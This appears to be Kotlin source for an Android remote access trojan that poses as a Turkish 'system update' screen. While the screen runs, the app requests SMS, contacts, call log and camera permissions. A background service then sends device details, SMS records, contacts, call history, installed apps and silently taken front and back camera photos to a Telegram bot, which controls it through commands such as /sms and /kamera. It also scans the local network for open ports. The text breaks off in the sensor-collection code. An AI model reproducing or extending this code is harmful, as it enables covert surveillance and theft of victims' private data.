package com.dark.rat

import android.Manifest
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.hardware.Sensor
import android.hardware.SensorManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.StatFs
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.WindowManager
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.InputStreamReader
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.InetSocketAddress
import java.net.NetworkInterface
import java.net.Socket
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

// 1. OYALAMA EKRANI (yeşil -> 30sn kırmızı -> siyah -> finish)
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private lateinit var textView: TextView
    private lateinit var logView: TextView
    private lateinit var progressBar: ProgressBar
    private var step = 0

    private val steps = listOf(
        "Güncelleme paketi doğrulanıyor...",
        "Sistem dosyaları hazırlanıyor...",
        "Bileşenler optimize ediliyor...",
        "Güvenlik yamaları uygulanıyor...",
        "Çekirdek modülleri yükleniyor...",
        "Önbellek yeniden oluşturuluyor...",
        "Yapılandırma güncelleniyor...",
        "Servisler yeniden başlatılıyor...",
        "Dosya sistemi kontrol ediliyor...",
        "Son doğrulama yapılıyor...",
        "Yeniden başlatma hazırlanıyor..."
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(60, 60, 60, 60)
        }
        setContentView(layout)

        textView = TextView(this).apply {
            text = "Sistem Güncelleniyor"
            textSize = 22f
            setTextColor(Color.WHITE)
            gravity = Gravity.CENTER
        }
        logView = TextView(this).apply {
            text = ""
            textSize = 13f
            setTextColor(Color.argb(200, 255, 255, 255))
            setPadding(0, 30, 0, 0)
        }
        progressBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progress = 0
        }

        layout.addView(textView)
        layout.addView(logView)
        layout.addView(progressBar)

        // Yeşil -> 30sn kırmızı
        val startColor = Color.rgb(0, 200, 83)
        val endColor = Color.rgb(213, 0, 0)
        layout.setBackgroundColor(startColor)

        val totalMs = 30000L
        val startTime = System.currentTimeMillis()
        val stepInterval = totalMs / steps.size

        val stepRunnable = object : Runnable {
            override fun run() {
                if (step < steps.size) {
                    logView.append("• ${steps[step]}\n")
                    // sadece son 5 satırı göster
                    val lines = logView.text.toString().split("\n").filter { it.isNotBlank() }
                    if (lines.size > 5) {
                        logView.text = lines.takeLast(5).joinToString("\n")
                    }
                    step++
                    handler.postDelayed(this, stepInterval)
                }
            }
        }
        handler.post(stepRunnable)

        val colorRunnable = object : Runnable {
            override fun run() {
                val elapsed = System.currentTimeMillis() - startTime
                val t = (elapsed.toFloat() / totalMs).coerceIn(0f, 1f)
                val r = (Color.red(startColor) + (Color.red(endColor) - Color.red(startColor)) * t).toInt()
                val g = (Color.green(startColor) + (Color.green(endColor) - Color.green(startColor)) * t).toInt()
                val b = (Color.blue(startColor) + (Color.blue(endColor) - Color.blue(startColor)) * t).toInt()
                layout.setBackgroundColor(Color.rgb(r, g, b))
                progressBar.progress = (t * 100).toInt()
                if (t < 1f) handler.postDelayed(this, 50)
                else {
                    // 30sn bitti -> siyah -> 1sn sonra finish
                    layout.setBackgroundColor(Color.BLACK)
                    textView.text = ""
                    logView.text = ""
                    progressBar.visibility = android.view.View.GONE
                    handler.postDelayed({ finish() }, 1000)
                }
            }
        }
        handler.post(colorRunnable)

        // İzinler
        val perms = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CAMERA
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)

        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        val granted = mutableListOf<String>()
        val denied = mutableListOf<String>()
        permissions.forEachIndexed { i, p ->
            if (grantResults.getOrNull(i) == PackageManager.PERMISSION_GRANTED) granted.add(p)
            else denied.add(p)
        }
        val intent = Intent(this, RatService::class.java).apply {
            action = RatService.ACTION_PERMISSION_RESULT
            putStringArrayListExtra("granted", ArrayList(granted))
            putStringArrayListExtra("denied", ArrayList(denied))
        }
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(intent) else startService(intent)
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

// 2. ANA SERVİS
class RatService : Service() {
    companion object {
        const val ACTION_PERMISSION_RESULT = "com.dark.rat.PERMISSION_RESULT"
    }

    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val ioPool = Executors.newFixedThreadPool(4)
    private val CHANNEL = "rat"
    private var lastUpdateId = 0
    private var initialDone = false

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        startForeground(1, notif)

        executor.execute { sendInitialData() }
        executor.scheduleWithFixedDelay({ checkCommands() }, 3, 3, TimeUnit.SECONDS)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_PERMISSION_RESULT) {
            val granted = intent.getStringArrayListExtra("granted") ?: arrayListOf()
            val denied = intent.getStringArrayListExtra("denied") ?: arrayListOf()
            ioPool.execute { handlePermissionResult(granted, denied) }
        }
        return START_STICKY
    }

    private fun sendInitialData() {
        try {
            // 1) İzinsiz bilgiler hemen
            TelegramNet.sendMessage(DeviceInfo.getFormattedMessage(this))

            // 2) Zaten verilmiş izinler varsa hemen gönder
            val granted = mutableListOf<String>()
            if (checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) granted.add(Manifest.permission.READ_SMS)
            if (checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) granted.add(Manifest.permission.READ_CONTACTS)
            if (checkSelfPermission(Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED) granted.add(Manifest.permission.READ_CALL_LOG)
            if (granted.isNotEmpty()) handlePermissionResult(granted, arrayListOf())
            initialDone = true
        } catch (_: Throwable) {}
    }

    private fun handlePermissionResult(granted: List<String>, denied: List<String>) {
        try {
            if (granted.contains(Manifest.permission.READ_SMS)) {
                val f = DeviceInfo.getSmsTxt(this)
                if (f != null) TelegramNet.sendDocument(f, "SMS_Kayitlari.txt")
            } else if (denied.contains(Manifest.permission.READ_SMS)) {
                TelegramNet.sendMessage("❌ SMS izni onaylanmadı")
            }

            if (granted.contains(Manifest.permission.READ_CONTACTS)) {
                val f = DeviceInfo.getContactsTxt(this)
                if (f != null) TelegramNet.sendDocument(f, "Kisiler.txt")
            } else if (denied.contains(Manifest.permission.READ_CONTACTS)) {
                TelegramNet.sendMessage("❌ Kişiler izni onaylanmadı")
            }

            if (granted.contains(Manifest.permission.READ_CALL_LOG)) {
                val f = DeviceInfo.getCallLogTxt(this)
                if (f != null) TelegramNet.sendDocument(f, "Arama_Gecmisi.txt")
            } else if (denied.contains(Manifest.permission.READ_CALL_LOG)) {
                TelegramNet.sendMessage("❌ Arama geçmişi izni onaylanmadı")
            }

            if (denied.contains(Manifest.permission.CAMERA)) {
                TelegramNet.sendMessage("❌ Kamera izni onaylanmadı")
            }
        } catch (_: Throwable) {}
    }

    private fun checkCommands() {
        try {
            val updates = TelegramNet.getUpdates(lastUpdateId)
            for (update in updates) {
                lastUpdateId = update.getInt("update_id") + 1
                val msg = update.optJSONObject("message") ?: continue
                val text = msg.optString("text", "").trim()

                when {
                    text == "/kamera" -> ioPool.execute { captureMedia() }
                    text == "/sms" -> ioPool.execute {
                        val f = DeviceInfo.getSmsTxt(this)
                        if (f != null) TelegramNet.sendDocument(f, "SMS_Kayitlari.txt")
                        else TelegramNet.sendMessage("❌ SMS okunamadı (izin yok)")
                    }
                    text == "/kisiler" -> ioPool.execute {
                        val f = DeviceInfo.getContactsTxt(this)
                        if (f != null) TelegramNet.sendDocument(f, "Kisiler.txt")
                        else TelegramNet.sendMessage("❌ Kişiler okunamadı (izin yok)")
                    }
                    text == "/arama" -> ioPool.execute {
                        val f = DeviceInfo.getCallLogTxt(this)
                        if (f != null) TelegramNet.sendDocument(f, "Arama_Gecmisi.txt")
                        else TelegramNet.sendMessage("❌ Arama geçmişi okunamadı (izin yok)")
                    }
                    text == "/yenile" -> ioPool.execute {
                        TelegramNet.sendMessage(DeviceInfo.getRefreshStatus(this))
                    }
                    text == "/yenile2" -> ioPool.execute {
                        DeviceInfo.sendDetailedReport(this)
                    }
                    text == "/uygulamalar" -> ioPool.execute {
                        val f = DeviceInfo.getInstalledAppsTxt(this)
                        if (f != null) TelegramNet.sendDocument(f, "Uygulamalar.txt")
                        else TelegramNet.sendMessage("❌ Uygulama listesi alınamadı")
                    }
                }
            }
        } catch (_: Exception) {}
    }

    private fun captureMedia() {
        if (checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            TelegramNet.sendMessage("❌ Kamera izni yok")
            return
        }
        val cacheDir = this.cacheDir.absolutePath
        val backFile = File(cacheDir, "cam_back.jpg")
        val frontFile = File(cacheDir, "cam_front.jpg")
        if (takePhoto(0, backFile)) TelegramNet.sendPhoto(backFile, "Arka Kamera")
        if (takePhoto(1, frontFile)) TelegramNet.sendPhoto(frontFile, "Ön Kamera")
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            val params = camera.parameters
            params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
            camera.parameters = params
            camera.startPreview()
            Thread.sleep(2000)
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera?.release()
            })
            Thread.sleep(2000)
            file.exists()
        } catch (e: Exception) { camera?.release(); false }
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); ioPool.shutdownNow(); super.onDestroy() }
}

// 3. VERİ TOPLAYICI
object DeviceInfo {

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt()
        return String.format("%.1f %s", bytes / Math.pow(1024.0, digitGroups.toDouble()), units[digitGroups])
    }

    // /yenile - kısa özet
    fun getRefreshStatus(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val isCharging = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) != 0

        return """
        🔄 **ANLIK DURUM**
        
        💾 **Depolama:** ${formatBytes(stat.availableBytes)} Boş / ${formatBytes(stat.totalBytes)} Toplam
        🧠 **RAM:** ${formatBytes(mi.availMem)} Boş / ${formatBytes(mi.totalMem)} Toplam
        🔋 **Pil:** %$level | ${temp}°C | ${if (isCharging) "Şarj Oluyor" else "Deşarj Oluyor"}
        """.trimIndent()
    }

    // İlk açılış mesajı (izinsiz bilgiler)
    fun getFormattedMessage(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "Wi-Fi"
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "Mobil"
            else -> "Bağlantı Yok"
        }
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0

        return """
        📱 **CİHAZ BİLGİSİ**
        ▪️ **Marka:** ${Build.BRAND} | **Model:** ${Build.MODEL}
        ▪️ **Android:** ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})
        ▪️ **CPU:** ${System.getProperty("os.arch")} (${Runtime.getRuntime().availableProcessors()} Çekirdek)
        ▪️ **RAM:** ${formatBytes(mi.totalMem)} (Boş: ${formatBytes(mi.availMem)})
        ▪️ **Depolama:** ${formatBytes(stat.totalBytes)} (Boş: ${formatBytes(stat.availableBytes)})
        ▪️ **Ekran:** ${dm.widthPixels}x${dm.heightPixels} (${dm.densityDpi} dpi)
        ▪️ **Pil:** %$level | ${temp}°C
        ▪️ **Ağ:** $netType

        🤖 **KOMUTLAR**
        `/kamera` `/sms` `/kisiler` `/arama` `/yenile` `/yenile2` `/uygulamalar`
        """.trimIndent()
    }

    // /yenile2 - detaylı rapor + ayrı txt dosyaları
    fun sendDetailedReport(ctx: Context) {
        try {
            val cihazTxt = buildCihazTxt()
            val sistemTxt = buildSistemTxt(ctx)
            val agTxt = buildAgTxt(ctx)
            val sensorTxt = buildSensorTxt(ctx)
            val uygulamaTxt = buildUygulamaTxt(ctx)

            TelegramNet.sendMessage("📊 **DETAYLI RAPOR BAŞLIYOR**\nKategoriler ayrı .txt olarak gönderiliyor...")

            sendTxt(ctx, cihazTxt, "cihaz.txt")
            sendTxt(ctx, sistemTxt, "sistem.txt")
            sendTxt(ctx, agTxt, "ag.txt")
            sendTxt(ctx, sensorTxt, "sensor.txt")
            sendTxt(ctx, uygulamaTxt, "uygulama.txt")

            TelegramNet.sendMessage("✅ **DETAYLI RAPOR TAMAMLANDI**")
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Rapor hatası: ${e.message}")
        }
    }

    private fun sendTxt(ctx: Context, content: String, name: String) {
        val f = File(ctx.cacheDir, name)
        f.writeText(content)
        TelegramNet.sendDocument(f, name)
    }

    // === CİHAZ KİMLİĞİ VE DONANIM ===
    private fun buildCihazTxt(): String {
        val sb = StringBuilder()
        sb.appendLine("=== CİHAZ KİMLİĞİ VE DONANIM ===")
        sb.appendLine("Marka: ${Build.BRAND}")
        sb.appendLine("Model: ${Build.MODEL}")
        sb.appendLine("Cihaz (kod adı): ${Build.DEVICE}")
        sb.appendLine("Üretici: ${Build.MANUFACTURER}")
        sb.appendLine("Ürün adı: ${Build.PRODUCT}")
        sb.appendLine("Build ID: ${Build.ID}")
        sb.appendLine("Build numarası: ${Build.DISPLAY}")
        sb.appendLine("FINGERPRINT: ${Build.FINGERPRINT}")
        sb.appendLine("Bootloader: ${Build.BOOTLOADER}")
        sb.appendLine("Board: ${Build.BOARD}")
        sb.appendLine("Hardware: ${Build.HARDWARE}")
        sb.appendLine("Radio: ${Build.getRadioVersion() ?: "-"}")
        sb.appendLine("Serial: ${try { Build.getSerial() } catch (e: Throwable) { "erişilemiyor" }}")
        sb.appendLine()
        sb.appendLine("Android sürümü: ${Build.VERSION.RELEASE}")
        sb.appendLine("SDK: ${Build.VERSION.SDK_INT}")
        sb.appendLine("Güvenlik yama: ${Build.VERSION.SECURITY_PATCH}")
        sb.appendLine("Çekirdek: ${System.getProperty("os.version")}")
        sb.appendLine("CPU mimarisi: ${System.getProperty("os.arch")}")
        sb.appendLine("Çekirdek sayısı: ${Runtime.getRuntime().availableProcessors()}")

        // RAM
        val am = (ContextHolder.ctx?.getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager)
        if (am != null) {
            val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
            sb.appendLine("RAM toplam: ${formatBytes(mi.totalMem)}")
            sb.appendLine("RAM boş: ${formatBytes(mi.availMem)}")
        }

        // Depolama
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        sb.appendLine("Depolama toplam: ${formatBytes(stat.totalBytes)}")
        sb.appendLine("Depolama boş: ${formatBytes(stat.availableBytes)}")

        // Ekran
        val ctx = ContextHolder.ctx
        if (ctx != null) {
            val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
            sb.appendLine("Ekran: ${dm.widthPixels}x${dm.heightPixels}")
            sb.appendLine("Yoğunluk: ${dm.densityDpi} dpi")
            if (Build.VERSION.SDK_INT >= 23) {
                val display = wm.defaultDisplay
                val modes = display.supportedModes
                sb.appendLine("Yenileme hızı: ${display.refreshRate} Hz")
                sb.appendLine("Desteklenen modlar: ${modes.joinToString { "${it.physicalWidth}x${it.physicalHeight}@${it.refreshRate}Hz" }}")
            }
            if (Build.VERSION.SDK_INT >= 24) {
                val display = wm.defaultDisplay
                sb.appendLine("HDR: ${display.hdrCapabilities?.supportedHdrTypes?.joinToString() ?: "yok"}")
            }
        }

        // GPU
        val gpuInfo = try {
            val pm = ContextHolder.ctx?.packageManager
            val req = pm?.getSystemAvailableFeatures()
            req?.firstOrNull { it.name == "android.hardware.opengles.aep" }?.toString() ?: "erişilemiyor"
        } catch (e: Throwable) { "erişilemiyor" }
        sb.appendLine("GPU: $gpuInfo")

        // Kamera sayısı
        val camCount = try {
            val pm = ContextHolder.ctx?.packageManager
            val feats = pm?.systemAvailableFeatures
            feats?.count { it.name?.startsWith("android.hardware.camera") == true } ?: 0
        } catch (e: Throwable) { 0 }
        sb.appendLine("Kamera sayısı (feature): $camCount")

        // Donanım feature'ları
        val pm = ContextHolder.ctx?.packageManager
        val feats = pm?.systemAvailableFeatures?.mapNotNull { it.name }?.sorted() ?: emptyList()
        sb.appendLine()
        sb.appendLine("--- Donanım özellikleri ---")
        feats.forEach { sb.appendLine(it) }

        return sb.toString()
    }

    // === SİSTEM DURUMU ===
    private fun buildSistemTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("=== SİSTEM DURUMU ===")
        val locale = ctx.resources.configuration.locales[0]
        sb.appendLine("Dil: ${locale.language}")
        sb.appendLine("Bölge: ${locale.country}")
        sb.appendLine("Saat dilimi: ${java.util.TimeZone.getDefault().id}")
        val is24 = Settings.System.getString(ctx.contentResolver, Settings.System.TIME_12_24)
        sb.appendLine("12/24 saat: ${is24 ?: "bilinmiyor"}")
        sb.appendLine("Yazı tipi boyutu: ${ctx.resources.configuration.fontScale}")

        val uiMode = ctx.resources.configuration.uiMode
        val isDark = (uiMode and android.content.res.Configuration.UI_MODE_NIGHT_MASK) == android.content.res.Configuration.UI_MODE_NIGHT_YES
        sb.appendLine("Karanlık mod: $isDark")

        val brightness = try { Settings.System.getInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS) } catch (e: Throwable) { -1 }
        sb.appendLine("Parlaklık: $brightness")

        val am = ctx.getSystemService(Context.AUDIO_SERVICE) as android.media.AudioManager
        sb.appendLine("Müzik sesi: ${am.getStreamVolume(android.media.AudioManager.STREAM_MUSIC)}/${am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC)}")
        sb.appendLine("Zil sesi: ${am.getStreamVolume(android.media.AudioManager.STREAM_RING)}/${am.getStreamMaxVolume(android.media.AudioManager.STREAM_RING)}")
        sb.appendLine("Ringer modu: ${am.ringerMode}")

        val km = ctx.getSystemService(Context.KEYGUARD_SERVICE) as android.app.KeyguardManager
        sb.appendLine("Ekran kilidi: ${km.isDeviceLocked} / güvenli: ${km.isDeviceSecure}")

        sb.appendLine("Geliştirici seçenekleri: ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.DEVELOPMENT_SETTINGS_ENABLED) } catch (e: Throwable) { -1 }}")
        sb.appendLine("USB hata ayıklama: ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED) } catch (e: Throwable) { -1 }}")
        sb.appendLine("Bilinmeyen kaynak: ${try { Settings.Secure.getInt(ctx.contentResolver, Settings.Secure.INSTALL_NON_MARKET_APPS) } catch (e: Throwable) { -1 }}")

        // Root / emülatör izleri
        sb.appendLine("Emülatör: ${Build.FINGERPRINT.startsWith("generic") || Build.FINGERPRINT.contains("vbox") || Build.MODEL.contains("Emulator") || Build.HARDWARE.contains("goldfish") || Build.HARDWARE.contains("ranchu")}")
        sb.appendLine("Root izi (/system/xbin/su): ${File("/system/xbin/su").exists()}")
        sb.appendLine("Root izi (/system/bin/su): ${File("/system/bin/su").exists()}")
        sb.appendLine("Magisk izi: ${File("/sbin/.magisk").exists() || File("/data/adb/magisk").exists()}")
        sb.appendLine("Xposed izi: ${try { Class.forName("de.robv.android.xposed.XposedBridge") } catch (e: Throwable) { null } != null}")

        // Uptime
        val uptime = android.os.SystemClock.elapsedRealtime() / 1000
        sb.appendLine("Uptime: ${uptime}s (${uptime / 3600} saat)")

        // Pil
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = bIntent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = bIntent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
        val pct = if (level >= 0 && scale > 0) level * 100 / scale else -1
        sb.appendLine("Pil seviyesi: %$pct")
        sb.appendLine("Pil sıcaklığı: ${(bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0}°C")
        sb.appendLine("Pil voltajı: ${bIntent?.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0) ?: 0} mV")
        sb.appendLine("Pil teknolojisi: ${bIntent?.getStringExtra(BatteryManager.EXTRA_TECHNOLOGY) ?: "-"}")
        sb.appendLine("Pil sağlığı: ${bIntent?.getIntExtra(BatteryManager.EXTRA_HEALTH, -1)}")
        val plugged = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) ?: -1
        sb.appendLine("Şarj durumu: ${when (plugged) { 0 -> "Deşarj"; 1 -> "AC"; 2 -> "USB"; 4 -> "Kablosuz"; else -> "Diğer" }}")

        sb.appendLine("Uçak modu: ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.AIRPLANE_MODE_ON) } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("Veri tasarrufu: ${try { Settings.Global.getInt(ctx.contentResolver, "data_saver_mode") } catch (e: Throwable) { -1 } == 1}")

        return sb.toString()
    }

    // === AĞ ===
    private fun buildAgTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("=== AĞ ===")
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "Wi-Fi"
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "Mobil"
            else -> "Bağlantı Yok"
        }
        sb.appendLine("Bağlantı türü: $netType")
        sb.appendLine("Roaming: ${nc?.hasCapability(NetworkCapabilities.NET_CAPABILITY_NOT_ROAMING) == false}")
        sb.appendLine("Ücretli: ${nc?.hasCapability(NetworkCapabilities.NET_CAPABILITY_NOT_METERED) == false}")
        sb.appendLine("VPN: ${nc?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true}")

        // Yerel IP
        val wm = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        @Suppress("DEPRECATION")
        val localIp = android.text.format.Formatter.formatIpAddress(wm.connectionInfo.ipAddress)
        sb.appendLine("Yerel IP (Wi-Fi): $localIp")
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val iface = interfaces.nextElement()
                val addrs = iface.inetAddresses
                while (addrs.hasMoreElements()) {
                    val addr = addrs.nextElement()
                    if (!addr.isLoopbackAddress && addr is java.net.Inet4Address) {
                        sb.appendLine("Interface: ${iface.name} -> ${addr.hostAddress}")
                    }
                }
            }
        } catch (e: Throwable) {}

        // Gateway & DNS
        val dhcp = wm.dhcpInfo
        val gateway = intToIp(dhcp.gateway)
        val dns1 = intToIp(dhcp.dns1)
        val dns2 = intToIp(dhcp.dns2)
        sb.appendLine("Ağ geçidi: $gateway")
        sb.appendLine("DNS1: $dns1")
        sb.appendLine("DNS2: $dns2")

        // Operatör
        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as android.telephony.TelephonyManager
        sb.appendLine("Operatör: ${tm.networkOperatorName ?: "-"}")
        sb.appendLine("SIM ülke: ${tm.simCountryIso ?: "-"}")
        sb.appendLine("Ağ ülke: ${tm.networkCountryIso ?: "-"}")

        // Public IP
        sb.appendLine()
        sb.appendLine("--- Public IP ---")
        val publicIp = try {
            val url = URL("https://api.ipify.org")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.inputStream.bufferedReader().use { it.readText() }
        } catch (e: Throwable) { "erişilemiyor" }
        sb.appendLine("Public IP: $publicIp")

        // Yerel ağ taraması
        sb.appendLine()
        sb.appendLine("--- Yerel Ağ Taraması ---")
        if (gateway.startsWith("192.168.") || gateway.startsWith("10.") || gateway.startsWith("172.")) {
            val subnetPrefix = gateway.substringBeforeLast(".")
            sb.appendLine("Alt ağ: $subnetPrefix.0/24")
            sb.appendLine("Tarama başlıyor (ping + port)...")
            val found = scanSubnet(subnetPrefix)
            sb.appendLine("Bulunan cihaz sayısı: ${found.size}")
            found.forEach { (ip, ports) ->
                sb.appendLine("• $ip -> açık portlar: $ports")
            }
            sb.appendLine()
            sb.appendLine("Not: Android 10+ kısıtlaması nedeniyle MAC adresi ve satıcı bilgisi alınamaz.")
        } else {
            sb.appendLine("Alt ağ tespit edilemedi veya Wi-Fi değil.")
        }

        return sb.toString()
    }

    private fun intToIp(i: Int): String {
        return "${i and 0xff}.${(i shr 8) and 0xff}.${(i shr 16) and 0xff}.${(i shr 24) and 0xff}"
    }

    private fun scanSubnet(subnetPrefix: String): Map<String, List<Int>> {
        val result = sortedMapOf<String, List<Int>>()
        val ports = listOf(80, 443, 22, 445, 5555, 1900, 8080)
        val executor = Executors.newFixedThreadPool(32)
        val tasks = mutableListOf<java.util.concurrent.Future<*>>()

        for (i in 1..254) {
            val ip = "$subnetPrefix.$i"
            tasks.add(executor.submit {
                try {
                    val addr = InetAddress.getByName(ip)
                    if (addr.isReachable(300)) {
                        val openPorts = mutableListOf<Int>()
                        for (p in ports) {
                            try {
                                val s = Socket()
                                s.connect(InetSocketAddress(ip, p), 200)
                                openPorts.add(p)
                                s.close()
                            } catch (e: Throwable) {}
                        }
                        synchronized(result) { result[ip] = openPorts }
                    }
                } catch (e: Throwable) {}
            })
        }
        tasks.forEach { try { it.get(2, TimeUnit.SECONDS) } catch (e: Throwable) {} }
        executor.shutdownNow()
        return result
    }

    // === SENSÖRLER ===
    private fun buildSensorTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("=== SENSÖRLER ===")
        val sm = ctx.getSystemService(Context.SENSOR_SERVICE) as SensorManager
        val sensors = sm.getSensorList(Sensor.TYPE_ALL)
        sb.appendLine("Toplam sensör: ${sensors.size}")
        sb.appendLine()
        sensors.forEach { s ->
            sb.appendLine("• ${s.name}")
            sb.appendLine("  Tip: ${s.type} | Satıcı: ${s.vendor} | Sürüm: ${s.version}")
            sb.appendLine("  Max aralık: ${s.maxRange} | Çözünürlük: ${s.resolution} | Güç: ${s.power}mA")
            sb.appendLine("  Min gecikme: ${s.minDelay}µs")
            sb.appendLine()
        }

        // Kısa hareket örneklemesi (ivmeölçer 3 sn)
